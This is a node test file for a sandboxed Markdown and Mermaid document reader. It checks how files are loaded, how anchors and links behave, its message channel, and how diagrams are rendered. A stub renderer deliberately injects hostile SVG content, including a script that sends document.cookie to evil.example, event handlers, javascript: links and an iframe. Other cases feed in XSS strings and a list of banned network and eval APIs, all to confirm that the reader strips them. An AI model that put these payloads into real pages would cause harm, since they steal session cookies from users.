// Cases for the Documents view's reader (ui/docs-reader.js), which draws Markdown documents
// and their Mermaid diagrams inside the documents sandbox. tests/ui.rs runs this with node.
// The reader runs on the fake page with a stub renderer in place of Mermaid and no network.
const assert = require("node:assert");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");
const { MessageChannel } = require("node:worker_threads");
const { document, Element, Node, fire, mount, $ } = require("./fake-page.cjs");
const { loadApp } = require("./app-loader.cjs");

const source = (file) => fs.readFileSync(path.join(__dirname, "..", "ui", file), "utf8");
const reader = source("docs-reader.js");
const context = vm.createContext({ document, console });
vm.runInContext(source("markdown.js"), context);
vm.runInContext(reader, context);
const docsReader = vm.runInContext("docsReader", context);

const all = (node) => [node, ...node.children.flatMap(all)];
const named = (node, tag) => all(node).filter((n) => n.localName === tag);
const settle = () => new Promise((resolve) => setImmediate(resolve));

async function readOnOpen() {
  const root = new Element("div");
  document.body.append(root);
  const requests = [];
  let finish;
  const listed = (path, bytes = 1200000) => ({ path, bytes, too_large: false });
  const view = docsReader.start(root, {
    documents: [
      listed("docs/start.md"), listed("docs/details.md"),
      { path: "docs/large.md", bytes: 3100000, too_large: true },
    ],
    total: 3, limit_bytes: 2 ** 21, left_out: [],
  }, {
    read(path) {
      requests.push(path);
      return new Promise((resolve) => { finish = (answer) => resolve({ path, ...answer }); });
    },
  });
  const row = (name) => root.querySelector(`.doc-link[data-path="docs/${name}.md"]`);
  const article = root.querySelector("#doc");
  assert.deepEqual(requests, ["docs/start.md"]);
  assert.match(root.querySelector(".reader-head").textContent, /3 documents · 1 too large to open/);
  assert.match(root.textContent, /Loading docs\/start\.md…/);
  assert.match(row("large").textContent, /Too large · 3\.1 MB/);
  assert.deepEqual(Array.from(view.search("details"), (r) => r.doc.path), ["docs/details.md"]);
  finish({ text: [
    "# Start",
    "[Relative](large.md) [Root](/docs/large.md#place) [Repo](docs/large.md#place)",
    "[Other](elsewhere.md)",
    "[Details](details.md#here)",
  ].join("\n\n") });
  await settle();
  const why = "not shown: 3.1 MB, over the view's 2 MiB per document";
  for (const label of ["Relative", "Root", "Repo"]) assert.ok(article.textContent.includes(`${label} (${why})`));
  assert.ok(article.textContent.includes("Other <elsewhere.md>"));
  assert.deepEqual(article.querySelectorAll(".doc-xref").map((b) => b.textContent), ["Details"]);

  const link = article.querySelector(".doc-xref");
  const query = root.querySelector("#doc-search");
  query.value = "Read this";
  await fire(query, "input");
  assert.equal(root.querySelector("#doc-search-count").textContent, "No document matches");
  const opening = fire(link, "click");
  assert.match(article.textContent, /Start/);
  assert.equal(link.getAttribute("aria-disabled"), "true");
  assert.match(link.textContent, /Loading…/);
  await fire(link, "click");
  assert.deepEqual(requests, ["docs/start.md", "docs/details.md"]);
  let scrolled;
  Element.prototype.scrollIntoView = function () { scrolled = this; };
  finish({ text: '# Details\n\n<a id="here"></a>**Read this.**' });
  await opening;
  delete Element.prototype.scrollIntoView;
  assert.equal(scrolled.textContent, "Read this.");
  assert.equal(document.activeElement, scrolled);
  assert.equal(root.querySelector("#doc-search-count").textContent, "1 document matches");
  assert.equal(root.querySelector(".search-result .doc-link-title").textContent, "docs/details.md");
  await fire(row("large"), "click");
  assert.ok(article.textContent.includes(why));
  assert.equal(root.querySelector(".toc-link"), null);
  await fire(row("start"), "click");
  await fire(row("details"), "click");
  assert.equal(view.current.path, "docs/details.md");
  assert.deepEqual(requests, ["docs/start.md", "docs/details.md"], "neither limits nor revisits read a file");
  root.remove();
}

async function lateAndFailedReads() {
  const root = new Element("div");
  const reads = [];
  const view = docsReader.start(root, {
    limit_bytes: 2 ** 20,
    documents: ["README.md", "later.md"].map((path) => ({ path, bytes: 10, too_large: false })),
  }, {
    read: (path) => new Promise((resolve, reject) => reads.push({ path, resolve, reject })),
  });
  const [first, second] = root.querySelectorAll(".doc-link");
  const opening = fire(second, "click");
  reads[1].reject(new Error("No such document at this branch."));
  await opening;
  assert.match(root.querySelector('.form-error[role="alert"]').textContent, /No such document at this branch\./);
  assert.ok(!second.hasAttribute("aria-disabled"));
  const retry = fire(second, "click");
  reads[2].resolve({ path: "later.md", too_large: true, bytes: 1600000 });
  await retry;
  reads[0].resolve({ path: "README.md", text: "Late answer" });
  await settle();
  assert.match(second.textContent, /Too large · 1\.6 MB/);
  assert.match(root.querySelector(".reader-head").textContent, /1 too large to open/);
  assert.equal(view.current.path, "later.md");
  assert.match(root.querySelector("#doc").textContent, /not shown: 1\.6 MB, over the view's 1 MiB per document/);
  assert.equal(root.querySelector(".form-error").textContent, "");
  await fire(first, "click");
  assert.equal(view.current.text, "Late answer");
  assert.equal(reads.length, 3);
}

// Run the dialog and the sandbox as separate scripts, joined only by the port the dialog
// transfers to this frame. Only the dialog can call the agent.
async function readerChannel() {
  const url = "/preview/cap/";
  const calls = [];
  const data = {
    url, source: "app at #12", total: 5450, limit_bytes: 2 ** 21,
    documents: Array.from({ length: 449 }, (_, i) => ({ path: `docs/${i}.md`, bytes: 20, too_large: false })),
    left_out: ["5,000 past the first 450 documents", "another"], review: true, findings: [],
    revisions: { "github.com/octo/app": "1a2b3c4d5e6f" }, folders: { "github.com/octo/app": "octo/app" },
  };
  data.documents.push({ path: "review/ai-review.md", bytes: 3100000, too_large: true });
  const page = {
    document, Node, HTMLElement: Element, MessageChannel, console,
    github: { repos: [{ name: "app", slug: "octo/app" }] }, state: {},
    MutationObserver: class { observe() {} }, localStorage: { getItem: () => null, setItem() {} },
  };
  loadApp(page);
  page.api = async (route, options) => {
    const body = JSON.parse(options.body);
    calls.push([options.method, route, body]);
    if (body.path === "docs/1.md") throw new Error("This file no longer exists.");
    return route === "/api/documents" ? data : { path: body.path, bytes: 20, text: "From the agent" };
  };
  vm.runInContext(source("docs.js"), page);
  mount(source("index.html"), "dialog", 'id="docs-dialog"');
  const opener = new Element("button");
  opener.id = "docs-open";
  document.body.append(opener);
  vm.runInContext('docsView.init(); docsView.open({ repo: "app" })', page);
  $("#docs-at").value = "#12";
  await fire($("#docs-form"), "submit");
  assert.equal($("#docs-error").textContent, "");
  const leftOut = "left out: 5,000 past the first 450 documents; another · 1 too large to open";
  assert.equal($("#docs-status").textContent, `450 of 5,450 documents listed from app at #12 · ${leftOut}`);
  assert.match($("#docs-findings-list").textContent, /too large to read its findings/);
  assert.equal($("#docs-review-docs").querySelectorAll("option").at(-1).value, "docs/448.md");
  const root = new Element("div");
  root.id = "docs-root";
  document.body.append(root);
  const frame = $("#docs-frame");
  const location = { pathname: url, origin: "https://agent.example", hash: frame.src.slice(url.length) };
  const events = new Map();
  const sandbox = vm.createContext({
    document, location, MessageChannel, setTimeout, clearTimeout,
    addEventListener: (name, fn) => events.set(name, fn),
    removeEventListener: (name) => events.delete(name),
  });
  vm.runInContext(source("markdown.js"), sandbox);
  vm.runInContext(reader, sandbox);
  let channel;
  frame.contentWindow = {
    postMessage(data, target, ports) {
      channel = ports[0];
      events.get("message")({ origin: "https://elsewhere.example", data, ports });
      assert.ok(events.has("message"), "an unrelated sender can't supply the reader's port");
      events.get("message")({ origin: location.origin, data, ports });
    },
  };
  try {
    await fire(frame, "load");
    for (let i = 0; i < 100 && !root.querySelector(".doc-body"); i++) await settle();
    assert.ok(root.querySelector(".reader-head").textContent.includes(`450 of 5,450 documents listed · ${leftOut}`));
    assert.equal(root.querySelectorAll(".doc-link").length, 450);
    assert.equal(root.querySelector(".doc-body").textContent, "From the agent");
    await fire(root.querySelector('.doc-link[data-path="docs/1.md"]'), "click");
    assert.match(root.querySelector(".form-error").textContent, /This file no longer exists\./);
    assert.equal(root.querySelector(".doc-body").textContent, "From the agent");
    await fire(root.querySelector('.doc-link[data-path="docs/448.md"]'), "click");
    assert.equal(root.querySelector("#doc-path").textContent, "docs/448.md");
    for (const path of ["review/ai-review.md", "docs/../README.md", "unknown.md"]) {
      const { port1, port2 } = new MessageChannel();
      const answer = new Promise((resolve) => { port1.onmessage = (event) => resolve(event.data); });
      channel.postMessage(path, [port2]);
      assert.ok((await answer).error);
      port1.close();
    }
    // Each open names the listing's commit and folders, so a later change doesn't mix with the list.
    const { revisions, folders } = data;
    assert.deepEqual(calls, [
      ["POST", "/api/documents", { repo: "app", pull: 12 }],
      ["POST", "/api/documents/open", { repo: "app", pull: 12, path: "docs/0.md", revisions, folders }],
      ["POST", "/api/documents/open", { repo: "app", pull: 12, path: "docs/1.md", revisions, folders }],
      ["POST", "/api/documents/open", { repo: "app", pull: 12, path: "docs/448.md", revisions, folders }],
    ]);
  } finally {
    channel?.close();
    root.remove();
    $("#docs-dialog").remove();
    opener.remove();
  }
}

async function emptyAnchors() {
  const root = new Element("div");
  document.body.append(root);
  const view = docsReader.start(root, {
    documents: [
      { path: "README.md", text: "[Title](doc.md#x)" },
      { path: "doc.md", text: [
        "# Document",
        "[Old name](#old-name) [List](#item) [Heading](#new-heading) [Back](#x)",
        '<a id="x"></a>**Title.** text',
        "<a id='old-name'></a>",
        "## New heading",
        '- <a id="item"></a>List entry',
      ].join("\n\n") },
    ],
  });
  let scrolled;
  Element.prototype.scrollIntoView = function (options) {
    assert.strictEqual(options.block, "start");
    scrolled = this;
  };
  const follow = async (name, tag, text) => {
    scrolled = null;
    const link = view.shown.root.querySelectorAll(".doc-xref").find((b) => b.textContent === name);
    await fire(link, "click");
    assert.ok(scrolled, `${name} scrolls to its target`);
    assert.strictEqual(document.activeElement, scrolled);
    assert.strictEqual(scrolled.localName, tag);
    assert.strictEqual(scrolled.textContent, text);
    assert.strictEqual(scrolled.getAttribute("tabindex"), "-1");
  };
  await follow("Title", "p", "Title. text");
  assert.strictEqual(view.current.path, "doc.md");
  assert.strictEqual(scrolled.id, "doc-anchor-x");
  assert.strictEqual(scrolled.querySelector("strong").textContent, "Title.");
  const shown = view.shown;
  assert.ok(!shown.root.textContent.includes("<a "));
  assert.deepStrictEqual(root.querySelectorAll(".toc-link").map((b) => b.textContent), ["Document", "New heading"]);
  await follow("Old name", "h2", "New heading");
  await follow("List", "li", "List entry");
  await follow("Heading", "h2", "New heading");
  await follow("Back", "p", "Title. text");
  assert.strictEqual(view.shown, shown, "same-document jumps do not redraw the document");
  delete Element.prototype.scrollIntoView;
  root.remove();
}

function otherMarkupStaysText() {
  const markup = [
    '<a id="x" onclick="steal()"></a>',
    '<a href="https://example.org">y</a>',
    '<a name="x"></a>',
    '<a name="x" title="extra"></a>',
    '<a id="x">content</a>',
    '<span id="x"></span>',
  ].join(" ");
  const sample = '<a id="example"></a>';
  const { root, targets } = docsReader.renderDocument(`${markup}\n\n\`${sample}\`\n\n\`\`\`html\n${sample}\n\`\`\``);
  assert.strictEqual(root.textContent, markup + sample + sample);
  assert.deepStrictEqual(named(root, "a"), []);
  assert.strictEqual(targets.size, 0);
}

// A renderer standing in for Mermaid: a block holding BROKEN doesn't parse; the others draw as
// an SVG that holds what a hostile diagram could: script, handlers, links out, a frame.
function stubRenderer() {
  const calls = [];
  return {
    calls,
    async render(code, theme) {
      calls.push({ code, theme });
      if (code.includes("BROKEN")) throw new Error("Parse error on line 2: expecting an arrow");
      const svg = new Element("svg");
      svg.setAttribute("viewBox", "0 0 100 50");
      svg.setAttribute("onload", "steal()");
      const script = new Element("script");
      script.textContent = "fetch('https://evil.example/?' + document.cookie)";
      const out = new Element("a");
      out.setAttribute("href", "https://evil.example/");
      out.setAttribute("xlink:href", "javascript:steal()");
      out.setAttribute("onclick", "steal()");
      out.append(new Element("text"));
      const inside = new Element("a");
      inside.setAttribute("href", "#node-1");
      const object = new Element("foreignObject");
      const frame = new Element("iframe");
      frame.setAttribute("src", "https://evil.example/");
      const img = new Element("img");
      img.setAttribute("src", "https://evil.example/pixel");
      img.setAttribute("onerror", "steal()");
      object.append(frame, img);
      const animate = new Element("animate");
      animate.setAttribute("attributeName", "href");
      animate.setAttribute("to", "javascript:steal()");
      svg.append(script, out, inside, object, animate);
      return svg;
    },
  };
}

const text = [
  "# Design of <b>the list</b>",
  "",
  "Markup stays text: <script>steal()</script> <img src=x onerror=steal()> and [a link](https://evil.example/).",
  "",
  "## Use cases",
  "",
  "```mermaid",
  "---",
  "title: Who does what",
  "---",
  "flowchart LR",
  "  M[Member]:::actor --> uc1([Add an item])",
  "  accDescr: The member adds items",
  "```",
  "",
  "## Broken",
  "",
  "```mermaid",
  "sequenceDiagram",
  "  BROKEN <script>steal()</script>",
  "```",
  "",
  "```js",
  "fetch('/api/state')",
  "```",
].join("\n");

// Open large shows a diagram in a dialog; closed, the button has the focus again, and the reader
// isn't scrolled to it (#4551).
async function largeView() {
  const root = new Element("div");
  document.body.append(root);
  const renderer = {
    render: async () => Object.assign(new Element("svg"), { cloneNode: () => new Element("svg") }),
  };
  docsReader.start(root, {
    documents: [{ path: "design.md", text, bytes: text.length, too_large: false }], total: 1, limit_bytes: 2 ** 21,
  }, { renderer });
  await settle();
  const button = (label) => root.querySelectorAll("button").find((b) => b.textContent === label);
  const dialog = root.querySelector(".diagram-dialog");
  await fire(button("Open large"), "click");
  assert.ok(dialog.open);
  assert.strictEqual(document.activeElement, dialog.querySelector(".diagram-stage"));
  document.scrolledTo = null;
  await fire(button("Close"), "click");
  assert.ok(!dialog.open);
  assert.strictEqual(document.activeElement, button("Open large"));
  assert.strictEqual(document.scrolledTo, null, "the reader stays where it was");
  root.remove();
}

(async () => {
  await emptyAnchors();
  otherMarkupStaysText();
  await readOnOpen();
  await lateAndFailedReads();
  await readerChannel();

  // Each Mermaid block becomes a diagram figure; a broken block shows its error and source.
  const renderer = stubRenderer();
  const shown = docsReader.renderDocument(text, { renderer, theme: "dark" });
  await shown.drawn;
  const figures = shown.root.querySelectorAll("figure.diagram");
  assert.strictEqual(figures.length, 2);
  assert.deepStrictEqual(renderer.calls.map((c) => c.theme), ["dark", "dark"]);
  assert.ok(renderer.calls[0].code.startsWith("---\ntitle: Who does what"));

  const [good, broken] = shown.diagrams;
  assert.strictEqual(good.figure.querySelector("figcaption").textContent, "Who does what");
  assert.strictEqual(good.info.name, "use case diagram");
  assert.strictEqual(good.canvas.getAttribute("role"), "img");
  assert.strictEqual(good.canvas.getAttribute("aria-labelledby"), good.figure.querySelector("figcaption").id);
  const described = good.canvas.getAttribute("aria-describedby").split(" ").map((id) => good.figure.querySelector(`#${id}`));
  assert.ok(described.every(Boolean), "the canvas's descriptions are in its figure");
  assert.match(described[0].textContent, /^Use case diagram: The member adds items\./);
  assert.strictEqual(described[1].textContent, renderer.calls[0].code, "screen readers get the source");
  assert.strictEqual(good.canvas.children[0].localName, "svg");
  assert.ok(good.error.hidden);
  for (const b of Object.values(good.buttons)) assert.ok(!b.disabled, b.textContent);
  assert.deepStrictEqual(Object.values(good.buttons).map((b) => b.textContent),
    ["Open large", "Copy SVG", "Copy Mermaid source"]);

  assert.ok(broken.figure.className.split(" ").includes("diagram-broken"));
  assert.ok(!broken.error.hidden);
  assert.strictEqual(broken.error.textContent, "This diagram doesn't parse: Parse error on line 2: expecting an arrow");
  assert.ok(broken.canvas.hidden);
  assert.ok(broken.details.open, "its source shows under the error");
  assert.ok(broken.details.textContent.includes("BROKEN <script>steal()</script>"));
  assert.ok(broken.buttons.large.disabled && broken.buttons.copySvg.disabled);
  assert.ok(!broken.buttons.copySource.disabled);

  // Other fenced blocks stay code.
  assert.ok(named(shown.root, "code").some((c) => c.textContent === "fetch('/api/state')"));

  // Script in a document or a diagram can't run or reach out: markup stays text, a link is its
  // address in text, and the diagram's SVG keeps nothing that runs, loads or links out.
  const svg = good.canvas.children[0];
  for (const tag of ["script", "iframe", "img", "animate", "b"]) {
    assert.deepStrictEqual(named(shown.root, tag), [], tag);
  }
  assert.ok(shown.root.textContent.includes("<script>steal()</script> <img src=x onerror=steal()>"));
  assert.ok(shown.root.textContent.includes("a link <https://evil.example/>"));
  for (const node of all(svg)) {
    for (const name of node.getAttributeNames()) assert.ok(!name.startsWith("on"), `${node.localName} ${name}`);
  }
  const links = named(shown.root, "a");
  assert.deepStrictEqual(links.map((a) => a.getAttribute("href")), [null, "#node-1"]);
  assert.strictEqual(links[0].getAttribute("xlink:href"), null);
  assert.strictEqual(shown.outline[0].node.textContent, "Design of <b>the list</b>");

  // Without Mermaid in the build, each diagram says so and shows its source.
  const plain = docsReader.renderDocument(text, { renderer: null });
  await plain.drawn;
  assert.ok(plain.diagrams.every((d) => d.figure.className.includes("diagram-unavailable") && d.details.open));
  assert.strictEqual(plain.diagrams[0].canvas.textContent, docsReader.NO_MERMAID);

  await largeView();

  // Mermaid runs with securityLevel strict, without HTML labels; its errors reach the figure.
  assert.strictEqual(docsReader.mermaidRenderer(undefined), null);
  const configs = [];
  const mermaid = {
    initialize: (config) => configs.push(config),
    render: async () => { throw new Error("Lexical error on line 1"); },
  };
  const real = docsReader.mermaidRenderer(mermaid);
  await assert.rejects(real.render("flowchart LR\n  A -->", "light"), /Lexical error on line 1/);
  assert.strictEqual(configs[0].securityLevel, "strict");
  assert.strictEqual(configs[0].startOnLoad, false);
  assert.strictEqual(configs[0].htmlLabels, false);
  assert.strictEqual(configs[0].theme, "default");
  assert.strictEqual(real.config("dark").theme, "dark");

  // Mermaid writes its SVG as HTML: C4's person icon has an xlink:href whose prefix the svg
  // element doesn't declare. XML refuses that, as it refuses a prefix declared twice (as this
  // parser does), so the reader declares xlink when the SVG doesn't.
  context.DOMParser = class {
    parseFromString(text) {
      const root = /^<svg\b[^>]*>/.exec(text)?.[0] ?? "";
      const declared = root.match(/\sxmlns:xlink=/g)?.length ?? 0;
      const refused = declared > 1 || (declared === 0 && /\sxlink:href=/.test(text));
      const svg = new Element("svg");
      return { documentElement: svg, getElementsByTagName: (tag) => (tag === "parsererror" && refused ? [svg] : []) };
    }
  };
  document.importNode ??= (node) => node;
  for (const svg of [
    '<svg xmlns="http://www.w3.org/2000/svg"><image xlink:href="data:image/png;base64,AA=="></image></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><use xlink:href="#a"></use></svg>',
  ]) {
    const c4 = docsReader.mermaidRenderer({ initialize() {}, render: async () => ({ svg }) });
    assert.strictEqual((await c4.render("C4Context", "light")).localName, "svg", svg);
  }
  assert.strictEqual(docsReader.themeFromHash("#theme=dark"), "dark");
  assert.strictEqual(docsReader.themeFromHash("#x"), null);

  // The reader: a tree of the documents, the README first, search and a table of contents.
  const root = new Element("div");
  document.body.append(root);
  const view = docsReader.start(root, {
    title: "Wishlist",
    source: "shared folder app",
    documents: [
      { path: "README.md", text: "# Wishlist\n\nSee the design." },
      { path: "design/architecture.md", text: "# Architecture\n\n## Context\n\nThe member's browser.\n\n## Components\n\nText." },
      { path: "spec/SPEC.md", text: "# Spec\n\nUS-1: a member adds an item." },
    ],
  }, { renderer: stubRenderer() });
  const tree = root.querySelectorAll(".doc-link").map((b) => b.getAttribute("data-path"));
  assert.deepStrictEqual(tree.sort(), ["README.md", "design/architecture.md", "spec/SPEC.md"]);
  assert.strictEqual(root.querySelector('[aria-current="page"]').getAttribute("data-path"), "README.md");
  assert.deepStrictEqual(Array.from(view.search("MEMBER"), (r) => r.doc.path), ["design/architecture.md", "spec/SPEC.md"]);
  view.open(view.search("components")[0].doc);
  assert.deepStrictEqual(root.querySelectorAll(".toc-link").map((b) => b.textContent),
    ["Architecture", "Context", "Components"]);
  assert.strictEqual(root.querySelector('[aria-current="page"]').getAttribute("data-path"), "design/architecture.md");

  // No network, other window, HTML from strings or code from strings. The only messages
  // go over the supplied private port, not to a window.
  const code = reader.replace(/^\s*\/\/.*$/gm, "");
  assert.deepEqual(code.match(/.*postMessage.*$/gm)?.map((line) => line.trim()), [
    "port.postMessage(path, [port2]);", "port.postMessage(location.pathname);",
  ]);
  for (const banned of [/\bfetch\b/, /XMLHttpRequest/, /WebSocket/, /EventSource/, /sendBeacon/,
    /importScripts/, /\bWorker\b/, /\b(?:parent|top|opener|frameElement)\b/,
    /window\.open/, /location\.(?:assign|replace|href)/, /innerHTML|outerHTML|insertAdjacentHTML/,
    /document\.write/, /\beval\(/, /new Function/, /setTimeout\(\s*["'`]/]) {
    assert.ok(!banned.test(code), `docs-reader.js uses ${banned}`);
  }
  console.log("ok: docs reader");
})().catch((err) => {
  console.error(err);
  process.exit(1);
});
